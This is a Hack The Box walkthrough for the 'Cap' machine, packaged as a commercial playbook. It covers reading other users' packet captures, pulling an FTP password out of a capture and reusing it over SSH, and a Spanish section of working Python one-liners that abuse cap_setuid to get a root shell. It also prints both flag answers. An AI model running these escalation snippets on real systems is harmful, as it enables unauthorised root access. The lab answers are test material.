# ⚡ SecLabs Playbook: Cap

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Cap** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Cap` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are open?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

**After running a "Security Snapshot", the browser is redirected to a path of the format** `/[something]/[id]`**, where** `[id]` **represents the id number of the scan. What is the** `[something]`

* **Observed Evidence / Output:** data

![step_02.png](./images/step_02.png)

**Are you able to get to other users' scans?**

* **Observed Evidence / Output:** yes

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the ID of the PCAP file that contains sensative data?

* **Observed Evidence / Output:** 0

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** Which application layer protocol in the pcap file can the sensetive data be found in?

* **Observed Evidence / Output:** ftp

![step_06.png](./images/step_06.png)

**We've managed to collect nathan's FTP password. On what other service does this password work?**

* **Observed Evidence / Output:** ssh

![step_07.png](./images/step_07.png)

**Submit the flag located in the nathan user's home directory.**

* **Observed Evidence / Output:** 0390cba37dda81b28c4cd07cbeb07f0b

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the full path to the binary on this machine has special capabilities that can be abused to obtain root privileges?

* **Observed Evidence / Output:** /usr/bin/python3.8

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** Submit the flag located in root's home directory.

* **Observed Evidence / Output:** 7c2f96d18962057bc15a4b323158063d

![step_10.png](./images/step_10.png)

> 
> 
> 
> # Escalada con `python3.8` que tiene `cap_setuid+eip`
> 

> **Assessment Query / Target Milestone:** > ## ¿Qué ves con `getcap`?
> 
> ```
> /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
> 
> ```
> 
> Significa que **ese binario** trae embebidas capacidades de Linux (file capabilities):
> 
> - `cap_setuid` → el proceso **puede** cambiar su UID (p. ej., a 0).
> - `+eip` → la capacidad está en los conjuntos **E**ffective, **I**nheritable y **P**ermitted del **archivo**.
>     
>     En la práctica, al ejecutar el binario obtendrás la cap al menos en **Permitted**; a veces no queda **Effective** “levantada” por restricciones del entorno (p. ej., `no_new_privs` heredado o cómo arranca el intérprete).
>     
> 
> Por eso, el simple:
> 
> ```bash
> /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
> 
> ```
> 
> puede fallar con **`Operation not permitted`**: tienes la cap en *Permitted* pero **no** en *Effective*.
> 
> ## Fix: levantar la cap a **Effective** con `libcap` y luego hacer `setuid(0)`
> 
> One-liner que funciona:
> 
> ```bash
> /usr/bin/python3.8 -c 'import ctypes,os
> libcap=ctypes.CDLL("libcap.so.2")
> CAP_SETUID=7; CAP_EFFECTIVE=2
> cap=libcap.cap_get_proc()
> libcap.cap_set_flag(cap, CAP_EFFECTIVE, 1, (ctypes.c_int*1)(CAP_SETUID), 1)
> libcap.cap_set_proc(cap)
> os.setuid(0); os.execl("/bin/bash","bash","-p")'
> 
> ```
> 
> ### Qué hace, paso a paso
> 
> 1. **Carga libcap**: `ctypes.CDLL("libcap.so.2")` para manipular capacidades del proceso.
> 2. **Lee capacidades del proceso**: `cap_get_proc()`.
> 3. **Activa CAP_SETUID en el set Effective**: `cap_set_flag(..., CAP_EFFECTIVE, ...)`.
> 4. **Aplica los cambios**: `cap_set_proc(cap)`.
> 5. **Cambia a root**: `os.setuid(0)`.
> 6. **Shell como root, preservando privilegios**: `bash -p`.
> 
> > Nota: no necesitas setgid(0) porque no tienes cap_setgid. Con EUID=0 basta.
> > 
> 
> ---
> 
> ## Comprobaciones útiles
> 
> Ver si realmente tienes la cap en **Permitted/Effective** y si heredas `no_new_privs`:
> 
> ```bash
> /usr/bin/python3.8 -c 's=open("/proc/self/status").read()
> print("\n".join(l for l in s.splitlines() if l.startswith(("CapPrm","CapEff","CapInh","NoNewPrivs"))))'
> 
> ```
> 
> - `CapPrm` con bit de `CAP_SETUID` y `CapEff` sin él ⇒ necesitas el snippet de `libcap`.
> - `NoNewPrivs: 1` ⇒ puede impedir aplicar caps al *exec*. Aun así, si `CapPrm` ya lo tienes, **promover a Effective** suele funcionar (como arriba).
> 
> ---
> 
> ## Variantes y alternativas
> 
> ### A) Variante con `setresuid` (libc)
> 
> Útil si `os.setuid` diera lata:
> 
> ```bash
> /usr/bin/python3.8 -c 'import ctypes,os
> libcap=ctypes.CDLL("libcap.so.2"); libc=ctypes.CDLL("libc.so.6")
> CAP_SETUID=7; CAP_EFFECTIVE=2
> cap=libcap.cap_get_proc()
> libcap.cap_set_flag(cap, CAP_EFFECTIVE, 1, (ctypes.c_int*1)(CAP_SETUID), 1)
> libcap.cap_set_proc(cap)
> libc.setresuid(0,0,0)
> os.execl("/bin/sh","sh","-p")'
> 
> ```
> 
> ### B) Script en fichero
> 
> ```bash
> cat >/tmp/cap2root.py <<'PY'
> import ctypes, os
> libcap=ctypes.CDLL("libcap.so.2")
> CAP_SETUID=7; CAP_EFFECTIVE=2
> cap=libcap.cap_get_proc()
> libcap.cap_set_flag(cap, CAP_EFFECTIVE, 1, (ctypes.c_int*1)(CAP_SETUID), 1)
> libcap.cap_set_proc(cap)
> os.setuid(0)
> os.execl("/bin/bash","bash","-p")
> PY
> /usr/bin/python3.8 /tmp/cap2root.py
> 
> ```
> 
> ### C) Si el binario con cap es **otro** (idea general)
> 
> El patrón es el mismo: **ejecuta el binario capado**, **promueve a Effective** la cap que te interesa y luego llama a la syscall correcta.
> 
> En este caso nos interesa `CAP_SETUID`; con otras caps (p. ej. `cap_net_bind_service`) *no* obtienes root, solo privilegios de red.
> 
> ---
> 
> ## Resumen para tu chuleta
> 
> - **Detección**: `getcap -r / 2>/dev/null | grep cap_setuid`
> - **Comprobación en proceso**: mira `CapPrm/CapEff` en `/proc/self/status`.
> - **Explotación**: activar `CAP_SETUID` en **Effective** con `libcap`, luego `setuid(0)` y shell `p`.
> 
> Corta-pega “ganador”:
> 
> ```bash
> /usr/bin/python3.8 -c 'import ctypes,os
> libcap=ctypes.CDLL("libcap.so.2"); CAP_SETUID=7; CAP_EFFECTIVE=2
> cap=libcap.cap_get_proc()
> libcap.cap_set_flag(cap, CAP_EFFECTIVE, 1, (ctypes.c_int*1)(CAP_SETUID), 1)
> libcap.cap_set_proc(cap)
> os.setuid(0); os.execl("/bin/bash","bash","-p")'
> 
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
